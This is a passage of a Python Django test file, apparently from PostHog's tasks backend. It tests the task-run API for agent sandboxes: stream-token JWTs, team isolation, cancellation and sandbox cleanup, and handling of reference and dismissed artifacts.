        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/stream_token/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertIn("token", data)
        # No proxy URL configured for this environment, so clients read from Django directly.
        self.assertIsNone(data["stream_base_url"])

        public_key = get_sandbox_jwt_public_key()
        decoded = jwt.decode(
            data["token"],
            public_key,
            audience="posthog:stream_read",
            algorithms=["RS256"],
        )

        self.assertEqual(decoded["run_id"], str(run.id))
        self.assertEqual(decoded["task_id"], str(task.id))
        self.assertEqual(decoded["team_id"], self.team.id)
        self.assertNotIn("user_id", decoded)
        self.assertIn("exp", decoded)

    @parameterized.expand([("acp", Task.Runtime.ACP), ("pi", Task.Runtime.PI)])
    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    def test_stream_token_returns_proxy_url_when_configured(self, _name, runtime):
        reset_sandbox_jwt_key_cache()

        task = self.create_task(runtime=runtime)
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        with (
            self.settings(TASKS_AGENT_PROXY_PUBLIC_URL="https://agent-proxy.example.com", DEBUG=False),
            patch("products.tasks.backend.presentation.views.api.observe_stream_token_routed") as observe_routed,
        ):
            response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/stream_token/")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["stream_base_url"], "https://agent-proxy.example.com")
        observe_routed.assert_called_once_with(task.origin_product, "proxy", False)

    @parameterized.expand(
        [
            ("resync_capable_client", "?resync=true", "https://agent-proxy.example.com", "proxy", True),
            ("legacy_client", "", None, "thin_tail_withheld", False),
        ]
    )
    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    def test_stream_token_routes_thin_tail_run_by_client_resync_support(
        self, _name, query, expected_base_url, expected_route, expected_resync_requested
    ):
        reset_sandbox_jwt_key_cache()

        task = self.create_task()
        run = TaskRun.objects.create(
            task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS, state={"stream_thin_tail": True}
        )

        with (
            self.settings(TASKS_AGENT_PROXY_PUBLIC_URL="https://agent-proxy.example.com", DEBUG=False),
            patch("products.tasks.backend.presentation.views.api.observe_stream_token_routed") as observe_routed,
        ):
            response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/stream_token/{query}")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["stream_base_url"], expected_base_url)
        observe_routed.assert_called_once_with(task.origin_product, expected_route, expected_resync_requested)

    def test_connection_token_cannot_access_other_team_run(self):
        other_org = Organization.objects.create(name="Other Org")
        other_team = Team.objects.create(organization=other_org, name="Other Team")
        other_task = Task.objects.create(
            team=other_team,
            title="Other Task",
            description="Description",
            origin_product=Task.OriginProduct.USER_CREATED,
        )
        other_run = TaskRun.objects.create(task=other_task, team=other_team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.get(
            f"/api/projects/@current/tasks/{other_task.id}/runs/{other_run.id}/connection_token/"
        )
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_stream_token_cannot_access_other_team_run(self):
        other_org = Organization.objects.create(name="Other Org")
        other_team = Team.objects.create(organization=other_org, name="Other Team")
        other_task = Task.objects.create(
            team=other_team,
            title="Other Task",
            description="Description",
            origin_product=Task.OriginProduct.USER_CREATED,
        )
        other_run = TaskRun.objects.create(task=other_task, team=other_team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.get(f"/api/projects/@current/tasks/{other_task.id}/runs/{other_run.id}/stream_token/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)


class TestTaskRunCancelAPI(BaseTaskAPITest):
    def _cancel_url(self, task, run) -> str:
        return f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/cancel/"

    def _create_run(self, task, **kwargs) -> TaskRun:
        kwargs.setdefault("status", TaskRun.Status.IN_PROGRESS)
        kwargs.setdefault("environment", TaskRun.Environment.CLOUD)
        return TaskRun.objects.create(task=task, team=self.team, **kwargs)

    @parameterized.expand([("success", False), ("retry", True)])
    @time_machine.travel("2026-09-18T12:00:00Z", tick=False)
    @patch("products.tasks.backend.temporal.process_task.activities.cleanup_sandbox.publish_task_run_stream_complete")
    @patch("products.tasks.backend.models.posthoganalytics.capture")
    @patch("products.tasks.backend.push_dispatcher.notify_task_run_cancelled")
    @patch("posthog.temporal.common.client.sync_connect")
    @patch("products.tasks.backend.facade.cancellation._signal_complete_task")
    @patch("products.tasks.backend.facade.api.send_cancel")
    def test_cancel_scheduled_run_before_dispatch(
        self,
        _name,
        fail_completion,
        mock_send_cancel,
        mock_signal,
        mock_connect,
        mock_notify,
        mock_capture,
        mock_complete,
    ):
        task = self.create_task()
        transaction_depth = len(connection.atomic_blocks)
        mock_notify.side_effect = lambda _run: self.assertEqual(len(connection.atomic_blocks), transaction_depth)
        run = task.create_run(
            scheduled_at=django_timezone.now() + timedelta(days=1),
            extra_state={"pending_dispatch": {"user_id": self.user.id, "posthog_mcp_scopes": "read_only"}},
        )

        def complete_stream(run_id: str, use_dedicated: bool, *, expected_generation: str) -> bool:
            assert expected_generation == "initial"
            self.assertEqual(len(connection.atomic_blocks), transaction_depth)
            cancelled_run = TaskRun.objects.get(id=run_id)
            assert cancelled_run.status == TaskRun.Status.CANCELLED
            assert cancelled_run.state["cancel_fallback_cleanup_complete"] is True
            return not (fail_completion and mock_complete.call_count == 1)

        mock_complete.side_effect = complete_stream
        first_status = status.HTTP_503_SERVICE_UNAVAILABLE if fail_completion else status.HTTP_202_ACCEPTED
        for expected_status in (first_status, status.HTTP_200_OK, status.HTTP_200_OK):
            response = self.client.post(self._cancel_url(task, run), {}, format="json")
            assert response.status_code == expected_status
        run.refresh_from_db()
        assert run.status == TaskRun.Status.CANCELLED
        assert run.completed_at is not None
        assert run.state["cancel_fallback_cleanup_complete"] is False
        assert mock_complete.call_count == (2 if fail_completion else 1)
        assert mock_complete.call_args.args[0] == str(run.id)
        mock_send_cancel.assert_not_called()
        mock_signal.assert_not_called()
        mock_connect.assert_not_called()
        mock_notify.assert_called_once()
        events = [c for c in mock_capture.call_args_list if c.kwargs.get("event") == "task_run_cancel_requested"]
        assert len(events) == 1
        assert events[0].kwargs["properties"]["workflow_signal_outcome"] == "not_needed"
        with time_machine.travel("2026-09-20T12:00:00Z", tick=False):
            assert materialize_due_scheduled_task_runs(100) == 0
        assert not TaskWorkflowDispatch.objects.for_team(self.team.id).filter(task_run=run).exists()

    @patch("products.tasks.backend.facade.api.create_sandbox_connection_token", return_value="token")
    @patch("products.tasks.backend.facade.api.send_cancel")
    @patch("products.tasks.backend.facade.cancellation._signal_complete_task", return_value="signaled")
    @patch("products.tasks.backend.temporal.process_task.activities.cleanup_sandbox.publish_task_run_stream_complete")
    def test_cancel_scheduled_run_signals_workflow_if_dispatch_wins(
        self, mock_complete, mock_signal, _mock_send_cancel, _mock_token
    ):
        task = self.create_task()
        run = task.create_run(scheduled_at=django_timezone.now() + timedelta(days=1))
        update_run = tasks_facade.update_task_run

        def dispatch_then_update(
            run_id: str | uuid.UUID, task_id: str | uuid.UUID, team_id: int, **kwargs: Any
        ) -> None:
            TaskRun.objects.filter(id=run.id).update(status=TaskRun.Status.QUEUED, queued_at=django_timezone.now())
            assert update_run(run_id, task_id, team_id, **kwargs) is None

        with patch("products.tasks.backend.facade.api.update_task_run", side_effect=dispatch_then_update):
            response = self.client.post(self._cancel_url(task, run), {}, format="json")

        assert response.status_code == status.HTTP_202_ACCEPTED
        run.refresh_from_db()
        assert run.status == TaskRun.Status.QUEUED
        assert not run.state.get("cancel_fallback_cleanup_complete")
        mock_complete.assert_not_called()
        mock_signal.assert_called_once()
        assert mock_signal.call_args.args[0].status == TaskRun.Status.QUEUED

    @parameterized.expand([("cancel", False), ("warm_release", True)])
    @patch("products.tasks.backend.models.posthoganalytics.capture")
    @patch("products.tasks.backend.facade.api.create_sandbox_connection_token", return_value="token")
    @patch("products.tasks.backend.facade.api.send_cancel")
    @patch("products.tasks.backend.facade.cancellation._signal_complete_task", return_value="signaled")
    def test_cancel_interrupts_turn_then_signals_workflow(
        self, _name, warm_release, mock_signal, mock_send_cancel, _mock_token, mock_capture
    ):
        task = self.create_task()
        run = self._create_run(task, state={"await_user_message": warm_release})
        order = MagicMock()
        order.attach_mock(mock_send_cancel, "send_cancel")
        order.attach_mock(mock_signal, "signal")

        response = self.client.post(
            self._cancel_url(task, run),
            {"reason": "changed my mind", "only_if_awaiting_first_message": warm_release},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_202_ACCEPTED)
        direct_calls = [name for name, _args, _kwargs in order.mock_calls if name in ("send_cancel", "signal")]
        self.assertEqual(direct_calls, ["send_cancel", "signal"])
        self.assertEqual(mock_signal.call_args.args[1], TaskRun.Status.CANCELLED)
        self.assertEqual(mock_signal.call_args.args[2], "changed my mind")

        run.refresh_from_db()
        self.assertEqual(run.status, TaskRun.Status.IN_PROGRESS)
        self.assertEqual(run.state.get("cancel_source"), "api")
        self.assertIsNotNone(run.state.get("cancel_requested_at"))
        self.assertEqual(run.state.get("cancel_requested_by_user_id"), self.user.id)

        cancel_events = [c for c in mock_capture.call_args_list if c.kwargs.get("event") == "task_run_cancel_requested"]
        self.assertEqual(len(cancel_events), 1)
        self.assertEqual(cancel_events[0].kwargs["properties"]["cancel_source"], "api")
        self.assertIs(cancel_events[0].kwargs["properties"]["warm_release"], warm_release)

    @patch("products.tasks.backend.facade.api.create_sandbox_connection_token", return_value="token")
    @patch("products.tasks.backend.facade.api.send_cancel")
    @patch("products.tasks.backend.facade.cancellation._signal_complete_task", return_value="workflow_gone")
    def test_cancel_finalizes_run_when_workflow_gone(self, _mock_signal, _mock_send_cancel, _mock_token):
        task = self.create_task()
        run = self._create_run(
            task,
            status=TaskRun.Status.NOT_STARTED,
            state={"sandbox_id": "sandbox-123"},
        )
        sandbox = MagicMock()
        sandbox.stop_agent_server.return_value.exit_code = 0
        assert reset_task_run_stream(str(run.id))

        with patch(
            "products.tasks.backend.temporal.process_task.activities.cleanup_sandbox.get_sandbox_class_for_sandbox_id",
            **{"return_value.get_by_id.return_value": sandbox},
        ):
            response = self.client.post(self._cancel_url(task, run), {}, format="json")

        self.assertEqual(response.status_code, status.HTTP_202_ACCEPTED)
        self.assertEqual(
            sandbox.method_calls,
            [
                call.stop_agent_server(),
                call.exit_status(),
                call.read_cpu_usage_usec(),
                call.read_billed_cpu_usage_usec(),
                call.destroy(),
            ],
        )
        redis = get_tasks_stream_redis_sync()
        stream_key = get_task_run_stream_key(str(run.id))
        assert redis.exists(get_task_run_stream_completed_key(stream_key))
        assert json.loads(redis.xrevrange(stream_key, count=1)[0][1][b"data"]) == {
            "type": "STREAM_STATUS",
            "status": "complete",
        }
        run.refresh_from_db()
        self.assertEqual(run.status, TaskRun.Status.CANCELLED)
        self.assertIsNotNone(run.completed_at)
        self.assertEqual(run.error_message, "Stopped by user")
        self.assertFalse(run.state["cancel_fallback_cleanup_complete"])

    @parameterized.expand(
        [
            ("user_created_task", Task.OriginProduct.USER_CREATED, TaskRun.Status.CANCELLED),
            (
                "task_analysis_whose_status_a_person_cannot_set",
                Task.OriginProduct.TASK_ANALYSIS,
                TaskRun.Status.IN_PROGRESS,
            ),
        ]
    )
    @patch("products.tasks.backend.facade.api.create_sandbox_connection_token", return_value="token")
    @patch("products.tasks.backend.facade.api.send_cancel")
    @patch("products.tasks.backend.facade.cancellation._signal_complete_task", return_value="workflow_gone")
    def test_cancel_revokes_gateway_tokens_when_workflow_gone(
        self, _name, origin_product, status_after_cancel, _mock_signal, _mock_send_cancel, _mock_token
    ):
        token_hash = "a" * 64
        task = self.create_task()
        Task.objects.filter(id=task.id).update(origin_product=origin_product)
        run = self._create_run(task, state={"sandbox_id": "sandbox-123", "gateway_token_hashes": [token_hash]})
        sandbox = MagicMock()
        sandbox.stop_agent_server.return_value.exit_code = 0
        assert reset_task_run_stream(str(run.id))

        with (
            override_settings(
                SANDBOX_AI_GATEWAY_URL="https://ai-gateway.example.com", SANDBOX_AI_GATEWAY_MINT_KEY="phs_test_mint"
            ),
            patch(
                "products.tasks.backend.temporal.process_task.activities.cleanup_sandbox.get_sandbox_class_for_sandbox_id",
                **{"return_value.get_by_id.return_value": sandbox},
            ),
            responses.RequestsMock(assert_all_requests_are_fired=False) as gateway,
        ):
            gateway.post("https://ai-gateway.example.com/v1/tokens/revoke", json={"revoked": True})
            response = self.client.post(self._cancel_url(task, run), {}, format="json")
            revoke_requests = [json.loads(call.request.body) for call in gateway.calls]

        self.assertEqual(response.status_code, status.HTTP_202_ACCEPTED)
        run.refresh_from_db()
        assert run.status == status_after_cancel
        assert revoke_requests == [{"token_hashes": [token_hash]}]
        assert "gateway_token_hashes" not in run.state

    @patch("products.tasks.backend.facade.api.create_sandbox_connection_token", return_value="token")
    @patch("products.tasks.backend.facade.api.send_cancel")
    @patch("products.tasks.backend.facade.cancellation._signal_complete_task", return_value="workflow_gone")
    def test_cancel_returns_503_when_workflow_gone_cleanup_fails(self, _mock_signal, _mock_send_cancel, _mock_token):
        task = self.create_task()
        run = self._create_run(task, state={"sandbox_id": "sandbox-123"})
        sandbox = MagicMock()
        sandbox.stop_agent_server.return_value.exit_code = 0
        sandbox.destroy.side_effect = RuntimeError("destroy failed")

        with (
            patch(
                "products.tasks.backend.temporal.process_task.activities.cleanup_sandbox.get_sandbox_class_for_sandbox_id",
                **{"return_value.get_by_id.return_value": sandbox},
            ),
            patch(
                "products.tasks.backend.temporal.process_task.activities.cleanup_sandbox.publish_task_run_stream_complete"
            ) as publish_complete,
        ):
            response = self.client.post(self._cancel_url(task, run), {}, format="json")

        self.assertEqual(response.status_code, status.HTTP_503_SERVICE_UNAVAILABLE)
        self.assertEqual(
            sandbox.method_calls,
            [
                call.stop_agent_server(),
                call.exit_status(),
                call.read_cpu_usage_usec(),
                call.read_billed_cpu_usage_usec(),
                call.destroy(),
            ],
        )
        publish_complete.assert_not_called()
        run.refresh_from_db()
        self.assertEqual(run.status, TaskRun.Status.IN_PROGRESS)

    @parameterized.expand([False, True])
    @override_settings(TASK_RUN_STREAM_GENERATION_ROTATION_ENABLED=True)
    @patch("products.tasks.backend.facade.api.create_sandbox_connection_token", return_value="token")
    @patch("products.tasks.backend.facade.api.send_cancel")
    @patch("products.tasks.backend.facade.cancellation._signal_complete_task", return_value="workflow_gone")
    def test_cancel_retry_repairs_stream_after_workflow_gone(
        self, resume_before_retry, _mock_signal, _mock_send_cancel, _mock_token
    ):
        task = self.create_task()
        run = self._create_run(task, state={"sandbox_id": "sandbox-123"})
        sandbox = MagicMock()
        sandbox.stop_agent_server.return_value.exit_code = 0
        assert reset_task_run_stream(str(run.id))
        generation = get_task_run_stream_generation(str(run.id))
        TaskRun.update_state_atomic(run.id, updates={"stream_generation": generation})

        with (
            patch(
                "products.tasks.backend.facade.cancellation.get_task_run_stream_generation",
                side_effect=ConnectionError("Redis unavailable"),
            ),
            patch(
                "products.tasks.backend.temporal.process_task.activities.cleanup_sandbox.get_sandbox_class_for_sandbox_id",
                **{"return_value.get_by_id.return_value": sandbox},
            ),
            patch(
                "products.tasks.backend.temporal.process_task.activities.cleanup_sandbox.publish_task_run_stream_complete",
                return_value=False,
            ),
        ):
            first_response = self.client.post(self._cancel_url(task, run), {}, format="json")
        run.refresh_from_db()
        assert run.state["cancel_fallback_stream_generation"] == generation
        assert run.status == TaskRun.Status.CANCELLED
        if resume_before_retry:
            assert reset_task_run_stream(str(run.id))
        second_response = self.client.post(self._cancel_url(task, run), {}, format="json")

        self.assertEqual(first_response.status_code, status.HTTP_503_SERVICE_UNAVAILABLE)
        self.assertEqual(second_response.status_code, status.HTTP_200_OK)
        self.assertEqual(
            sandbox.method_calls,
            [
                call.stop_agent_server(),
                call.exit_status(),
                call.read_cpu_usage_usec(),
                call.read_billed_cpu_usage_usec(),
                call.destroy(),
            ],
        )
        completed_key = get_task_run_stream_completed_key(get_task_run_stream_key(str(run.id)))
        self.assertEqual(bool(get_tasks_stream_redis_sync().exists(completed_key)), not resume_before_retry)
        run.refresh_from_db()
        self.assertEqual(run.status, TaskRun.Status.CANCELLED)
        self.assertFalse(run.state["cancel_fallback_cleanup_complete"])

    @patch("products.tasks.backend.facade.api.create_sandbox_connection_token", return_value="token")
    @patch("products.tasks.backend.facade.api.send_cancel")
    def test_cancel_preserves_terminal_status_when_workflow_closes_during_signal(self, mock_send_cancel, _mock_token):
        task = self.create_task()
        run = self._create_run(task)

        def close_workflow(*_args):
            TaskRun.objects.filter(id=run.id).update(
                status=TaskRun.Status.COMPLETED,
                completed_at=django_timezone.now(),
            )
            return "workflow_gone"

        with patch("products.tasks.backend.facade.cancellation._signal_complete_task", side_effect=close_workflow):
            response = self.client.post(self._cancel_url(task, run), {}, format="json")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_send_cancel.assert_called_once()
        run.refresh_from_db()
        self.assertEqual(run.status, TaskRun.Status.COMPLETED)

    @patch("products.tasks.backend.facade.api.send_cancel")
    @patch("products.tasks.backend.facade.cancellation._signal_complete_task")
    def test_cancel_already_terminal_is_idempotent(self, mock_signal, mock_send_cancel):
        task = self.create_task()
        run = self._create_run(task, status=TaskRun.Status.COMPLETED)

        response = self.client.post(self._cancel_url(task, run), {}, format="json")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_signal.assert_not_called()
        mock_send_cancel.assert_not_called()
        run.refresh_from_db()
        self.assertEqual(run.status, TaskRun.Status.COMPLETED)

    @patch("products.tasks.backend.facade.api.send_cancel")
    @patch("products.tasks.backend.facade.cancellation._signal_complete_task")
    def test_cancel_rejects_local_runs(self, mock_signal, _mock_send_cancel):
        task = self.create_task()
        run = self._create_run(task, environment=TaskRun.Environment.LOCAL)

        response = self.client.post(self._cancel_url(task, run), {}, format="json")

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        mock_signal.assert_not_called()
        run.refresh_from_db()
        self.assertEqual(run.status, TaskRun.Status.IN_PROGRESS)

    @parameterized.expand(
        [
            ("connect_fails", [(RuntimeError("connection refused"), None)], False),
            (
                "signal_response_is_lost",
                [(None, RPCError("deadline exceeded", RPCStatusCode.DEADLINE_EXCEEDED, b""))],
                True,
            ),
            (
                "connect_fails_on_the_retry_of_a_lost_signal_response",
                [
                    (None, RPCError("deadline exceeded", RPCStatusCode.DEADLINE_EXCEEDED, b"")),
                    (RuntimeError("connection refused"), None),
                ],
                True,
            ),
        ]
    )
    @patch("products.tasks.backend.facade.api.create_sandbox_connection_token", return_value="token")
    @patch("products.tasks.backend.facade.api.send_cancel")
    @patch("products.tasks.backend.facade.cancellation.sync_connect")
    def test_cancel_returns_503_when_temporal_unavailable(
        self, _name, attempts, keeps_marker, mock_connect, _mock_send_cancel, _mock_token
    ):
        task = self.create_task()
        run = self._create_run(task)

        for connect_error, signal_error in attempts:
            mock_connect.side_effect = connect_error
            mock_connect.return_value.get_workflow_handle.return_value.signal = AsyncMock(side_effect=signal_error)
            response = self.client.post(self._cancel_url(task, run), {}, format="json")
            self.assertEqual(response.status_code, status.HTTP_503_SERVICE_UNAVAILABLE)

        run.refresh_from_db()
        self.assertEqual(run.status, TaskRun.Status.IN_PROGRESS)
        self.assertEqual("cancel_requested_at" in run.state, keeps_marker)

    def test_cancel_unknown_run_returns_404(self):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{uuid.uuid4()}/cancel/", {}, format="json"
        )

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)


class TestTaskRunPostHogReferencesAPI(BaseTaskAPITest):
    @patch("products.tasks.backend.presentation.views.api.is_sandbox_agent_request", return_value=True)
    @patch("products.tasks.backend.facade.api._agent_thread_updates_enabled", return_value=True)
    def test_registers_idempotent_reference_artifacts_and_announces_them_once(
        self, _enabled: MagicMock, _agent: MagicMock
    ) -> None:
        task = self.create_task()
        run = task.create_run(environment=TaskRun.Environment.CLOUD)
        url = f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/references/"
        reference = {
            "name": "Checkout funnel",
            "object_kind": "insight",
            "object_id": "9pQx3",
            "source_message_id": "turn-1-message-1",
        }

        first = self.client.post(url, {"references": [reference]}, format="json")
        run.refresh_from_db()
        task.refresh_from_db()
        first_run_updated_at = run.updated_at
        first_task_activity_at = task.last_activity_at
        retry = self.client.post(url, {"references": [reference]}, format="json")
        run.refresh_from_db()
        task.refresh_from_db()
        self.assertEqual(run.updated_at, first_run_updated_at)
        self.assertEqual(task.last_activity_at, first_task_activity_at)
        second_message = self.client.post(
            url,
            {"references": [{**reference, "source_message_id": "turn-2-message-1"}]},
            format="json",
        )

        self.assertEqual(first.status_code, status.HTTP_200_OK)
        self.assertEqual(retry.status_code, status.HTTP_200_OK)
        self.assertEqual(second_message.status_code, status.HTTP_200_OK)
        run.refresh_from_db()
        self.assertEqual(len(run.artifacts), 1)
        artifact = run.artifacts[0]
        self.assertEqual(artifact["type"], "reference")
        self.assertEqual(artifact["source"], "posthog_object")
        self.assertNotIn("storage_path", artifact)
        self.assertEqual(artifact["metadata"]["occurrence_count"], 2)
        self.assertEqual(
            artifact["metadata"]["source_message_ids"],
            ["turn-1-message-1", "turn-2-message-1"],
        )
        events = TaskThreadMessage.objects.for_team(self.team.id).filter(
            task=task,
            event="artifact_created",
            payload__artifact_id=artifact["id"],
        )
        self.assertEqual(events.count(), 1)
        self.assertEqual(events.get().payload["reference_type"], "posthog_object")

    @patch("products.tasks.backend.facade.api._agent_thread_updates_enabled", return_value=True)
    def test_non_creator_cannot_register_references(self, _enabled: MagicMock) -> None:
        task = self.create_task()
        run = task.create_run(environment=TaskRun.Environment.CLOUD)
        other = self.create_organization_user()
        self.client.force_authenticate(other)

        response = self.client.post(
            f"/api/projects/{self.team.id}/tasks/{task.id}/runs/{run.id}/artifacts/references/",
            {
                "references": [
                    {
                        "name": "Checkout funnel",
                        "object_kind": "insight",
                        "object_id": "9pQx3",
                        "source_message_id": "turn-1-message-1",
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
        run.refresh_from_db()
        self.assertEqual(run.artifacts or [], [])
        self.assertFalse(
            TaskThreadMessage.objects.for_team(self.team.id).filter(task=task, event="artifact_created").exists()
        )

    @patch("products.tasks.backend.facade.api._agent_thread_updates_enabled", return_value=True)
    def test_user_registered_reference_is_user_attributed_and_silent(self, _enabled: MagicMock) -> None:
        task = self.create_task()
        run = task.create_run(environment=TaskRun.Environment.CLOUD)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/references/",
            {
                "references": [
                    {
                        "name": "Checkout funnel",
                        "object_kind": "insight",
                        "object_id": "9pQx3",
                        "source_message_id": "turn-1-message-1",
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        run.refresh_from_db()
        artifact = run.artifacts[0]
        self.assertEqual(artifact["uploaded_by"], "user")
        self.assertEqual(artifact["uploaded_by_user_id"], self.user.id)
        self.assertFalse(
            TaskThreadMessage.objects.for_team(self.team.id).filter(task=task, event="artifact_created").exists()
        )

    def test_reference_artifacts_are_capped_per_run(self) -> None:
        from products.tasks.backend.facade.api import MAX_RUN_REFERENCE_ARTIFACTS

        task = self.create_task()
        run = task.create_run(environment=TaskRun.Environment.CLOUD)
        url = f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/references/"

        for batch_start in range(0, MAX_RUN_REFERENCE_ARTIFACTS + 10, 50):
            references = [
                {
                    "name": f"Insight {index}",
                    "object_kind": "insight",
                    "object_id": f"id-{index}",
                    "source_message_id": "turn-1-message-1",
                }
                for index in range(batch_start, batch_start + 50)
            ]
            response = self.client.post(url, {"references": references}, format="json")
            self.assertEqual(response.status_code, status.HTTP_200_OK)

        run.refresh_from_db()
        reference_entries = [entry for entry in run.artifacts if entry.get("type") == "reference"]
        self.assertEqual(len(reference_entries), MAX_RUN_REFERENCE_ARTIFACTS)

        # An update to an existing entry still lands once the cap is reached.
        update = self.client.post(
            url,
            {
                "references": [
                    {
                        "name": "Insight 0",
                        "object_kind": "insight",
                        "object_id": "id-0",
                        "source_message_id": "turn-2-message-1",
                    }
                ]
            },
            format="json",
        )
        self.assertEqual(update.status_code, status.HTTP_200_OK)
        run.refresh_from_db()
        updated = next(entry for entry in run.artifacts if entry["metadata"].get("object_id") == "id-0")
        self.assertEqual(updated["metadata"]["occurrence_count"], 2)

    def test_download_of_reference_artifact_returns_404(self) -> None:
        task = self.create_task()
        run = task.create_run(environment=TaskRun.Environment.CLOUD)
        url = f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/references/"
        self.client.post(
            url,
            {
                "references": [
                    {
                        "name": "Checkout funnel",
                        "object_kind": "insight",
                        "object_id": "9pQx3",
                        "source_message_id": "turn-1-message-1",
                    }
                ]
            },
            format="json",
        )
        run.refresh_from_db()
        artifact_id = run.artifacts[0]["id"]

        response = self.client.get(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/{artifact_id}/download/"
        )

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)


class TestTaskRunArtifactDismissAPI(BaseTaskAPITest):
    def _create_run_with_artifacts(self) -> tuple[Task, TaskRun]:
        task = self.create_task()
        run = task.create_run(environment=TaskRun.Environment.CLOUD)
        run.artifacts = [
            build_task_artifact_entry(
                artifact_id=artifact_id,
                name=name,
                artifact_type="output",
                source="agent_output",
                size=1024,
                content_type="text/markdown",
                storage_path=f"tasks/artifacts/team_{self.team.id}/task_{task.id}/run_{run.id}/{artifact_id}_{name}",
            )
            for artifact_id, name in (
                ("artifact-1", "report.md"),
                ("artifact-2", "report.md"),
                ("artifact-3", "chart.png"),
            )
        ]
        run.save(update_fields=["artifacts", "updated_at"])
        return task, run

    def _dismiss(self, task: Task, run: TaskRun, artifact_ids: list[str], dismissed: bool):
        return self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/dismiss/",
            {"artifact_ids": artifact_ids, "dismissed": dismissed},
            format="json",
        )

    def test_dismiss_flags_only_the_requested_artifacts_and_can_be_undone(self):
        task, run = self._create_run_with_artifacts()

        response = self._dismiss(task, run, ["artifact-1", "artifact-2"], True)

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        run.refresh_from_db()
        dismissed_at = {artifact["id"]: artifact.get("dismissed_at") for artifact in run.artifacts}
        self.assertIsNotNone(dismissed_at["artifact-1"])
        self.assertIsNotNone(dismissed_at["artifact-2"])
        self.assertIsNone(dismissed_at.get("artifact-3"))
        self.assertEqual([artifact["id"] for artifact in response.json()["artifacts"]], list(dismissed_at))

        self.assertEqual(self._dismiss(task, run, ["artifact-1", "artifact-2"], False).status_code, status.HTTP_200_OK)
        run.refresh_from_db()
        self.assertTrue(all("dismissed_at" not in artifact for artifact in run.artifacts))

    def test_dismiss_unknown_artifact_leaves_the_manifest_alone(self):
        task, run = self._create_run_with_artifacts()

        response = self._dismiss(task, run, ["artifact-1", "artifact-missing"], True)

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
        self.assertEqual(response.json()["error"], "Artifact not found on this run")
        run.refresh_from_db()
        self.assertTrue(all(artifact.get("dismissed_at") is None for artifact in run.artifacts))

    @patch("posthog.storage.object_storage.get_presigned_url")
    @patch("posthog.storage.object_storage.tag")
    @patch("posthog.storage.object_storage.head_object")
    def test_dismissal_survives_a_finalize_upload_that_overlaps_it(self, mock_head_object, mock_tag, mock_presign):
        task, run = self._create_run_with_artifacts()
        new_artifact_id = uuid.uuid4().hex
        storage_path = f"{run.get_artifact_s3_prefix()}/{new_artifact_id[:8]}_summary.pdf"
        mock_presign.return_value = None

        # Dismissing from inside head_object lands the dismissal in the window where finalize has
        # read the manifest but not yet written it — the overlap when an agent revises a file the
        # user is dismissing.
        def dismiss_mid_flight(_storage_path):
            self._dismiss(task, run, ["artifact-1"], True)
            return {"ContentLength": 4096, "ContentType": "application/pdf"}

        mock_head_object.side_effect = dismiss_mid_flight

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/finalize_upload/",
            {
                "artifacts": [
                    {
                        "id": new_artifact_id,
                        "name": "summary.pdf",
                        "type": "output",
                        "source": "agent_output",
                        "storage_path": storage_path,
                        "content_type": "application/pdf",
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        run.refresh_from_db()
        artifacts_by_id = {artifact["id"]: artifact for artifact in run.artifacts}
        self.assertIsNotNone(artifacts_by_id["artifact-1"].get("dismissed_at"))
        self.assertIn(new_artifact_id, artifacts_by_id)


class TestTaskRunSessionLogsAPI(BaseTaskAPITest):
    """Tests for the GET .../session_logs/ endpoint that returns filtered log entries."""

    def _make_session_update_entry(self, session_update_type: str, timestamp: str, **extra) -> dict:
        """Build a log entry with session/update notification."""
        return {
            "type": "notification",
            "timestamp": timestamp,
            "notification": {
                "jsonrpc": "2.0",
                "method": "session/update",
                "params": {
                    "update": {
                        "sessionUpdate": session_update_type,
                        **extra,
                    }
                },
            },
        }

    def _make_posthog_entry(self, method: str, timestamp: str, **params) -> dict:
        """Build a log entry with a _posthog/* notification."""
        return {
            "type": "notification",
            "timestamp": timestamp,
            "notification": {
                "jsonrpc": "2.0",
                "method": method,
                "params": params,
            },
        }

    def _seed_log(self, task, run, entries: list[dict]):
        """Write entries directly to S3 as JSONL (bypasses append_log filtering)."""
        content = "\n".join(json.dumps(e) for e in entries)
